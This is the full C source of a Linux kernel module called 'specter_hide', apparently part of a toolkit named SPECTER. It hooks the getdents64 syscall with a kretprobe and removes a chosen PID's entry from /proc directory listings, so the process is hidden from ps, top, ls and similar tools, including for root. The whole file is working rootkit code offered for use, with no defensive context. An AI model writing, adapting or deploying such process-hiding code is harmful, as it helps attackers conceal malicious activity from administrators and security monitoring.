// SPDX-License-Identifier: GPL-2.0
/*
 * specter_hide — hide one PID from getdents64() listings.
 *
 * Works by attaching a kretprobe to the getdents64 syscall, filtering out the
 * directory entry whose numeric name equals `hidden_pid`, and compacting the
 * returned buffer. This hides the process from `ls /proc`, `ps`, `top`, `htop`
 * and any other user-space tool that enumerates /proc via getdents64 — including
 * root. Direct access to /proc/<pid> still works if the PID is known.
 *
 * Requires Linux 5.8+ (copy_from_user_nofault/copy_to_user_nofault).
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/ptrace.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/string.h>
#include <linux/stddef.h>
#include <linux/version.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("infosec-gr");
MODULE_DESCRIPTION("SPECTER S3: hide a PID from getdents64 listings");

static ulong hidden_pid = 0;
module_param(hidden_pid, ulong, 0644);
MODULE_PARM_DESC(hidden_pid, "PID to hide from getdents64 listings (0 = disabled)");

struct linux_dirent64_local {
	u64 d_ino;
	s64 d_off;
	unsigned short d_reclen;
	unsigned char d_type;
	char d_name[];
};

#ifdef CONFIG_X86_64
#define SYSCALL_ARG2(regs) ((regs)->si)
#define SYSCALL_ARG3(regs) ((regs)->dx)
#define GETDENTS_SYMBOL "__x64_sys_getdents64"
#elif defined(CONFIG_ARM64)
#define SYSCALL_ARG2(regs) ((regs)->regs[1])
#define SYSCALL_ARG3(regs) ((regs)->regs[2])
#define GETDENTS_SYMBOL "__arm64_sys_getdents64"
#else
#error "specter_hide: only x86_64 and arm64 are supported"
#endif

static int is_hidden_dirent(const char *name)
{
	unsigned long value = 0;
	const char *p;

	if (!hidden_pid || !name || !*name)
		return 0;
	for (p = name; *p; p++) {
		if (*p < '0' || *p > '9')
			return 0;
		value = value * 10 + (unsigned long)(*p - '0');
		if (value > hidden_pid)
			return 0;
	}
	return value == hidden_pid;
}

static int getdents_ret_handler(struct kretprobe_instance *ri,
				struct pt_regs *regs)
{
	long ret = (long)regs_return_value(regs);
	void __user *ubuf;
	size_t count, offset = 0, out = 0;
	unsigned char *buf;

	if (!hidden_pid || ret <= 0)
		return 0;

	ubuf = (void __user *)SYSCALL_ARG2(regs);
	count = (size_t)SYSCALL_ARG3(regs);
	if ((size_t)ret > count || ret > (1 << 20))
		return 0;

	buf = kmalloc((size_t)ret, GFP_ATOMIC);
	if (!buf)
		return 0;
	if (copy_from_user_nofault(buf, ubuf, (size_t)ret)) {
		kfree(buf);
		return 0;
	}

	while (offset < (size_t)ret) {
		struct linux_dirent64_local *d =
			(struct linux_dirent64_local *)(buf + offset);
		size_t name_off = offsetof(struct linux_dirent64_local, d_name);

		if (d->d_reclen < name_off + 2 ||
		    offset + d->d_reclen > (size_t)ret)
			break;

		if (!is_hidden_dirent(d->d_name)) {
			if (out != offset)
				memmove(buf + out, d, d->d_reclen);
			out += d->d_reclen;
		}
		offset += d->d_reclen;
	}

	if (out != (size_t)ret &&
	    !copy_to_user_nofault(ubuf, buf, out))
		regs_set_return_value(regs, out);

	kfree(buf);
	return 0;
}

static struct kretprobe getdents_krp = {
	.handler = getdents_ret_handler,
	.maxactive = 64,
};

static int __init specter_hide_init(void)
{
	int ret;

	if (!hidden_pid) {
		pr_info("specter_hide: hidden_pid=0, module is a no-op\n");
		return 0;
	}

	getdents_krp.kp.symbol_name = GETDENTS_SYMBOL;
	ret = register_kretprobe(&getdents_krp);
	if (ret) {
		pr_err("specter_hide: register_kretprobe(%s) failed: %d\n",
		       GETDENTS_SYMBOL, ret);
		return ret;
	}

	pr_info("specter_hide: hiding pid %lu from getdents64\n", hidden_pid);
	return 0;
}

static void __exit specter_hide_exit(void)
{
	unregister_kretprobe(&getdents_krp);
	pr_info("specter_hide: unloaded\n");
}

module_init(specter_hide_init);
module_exit(specter_hide_exit);
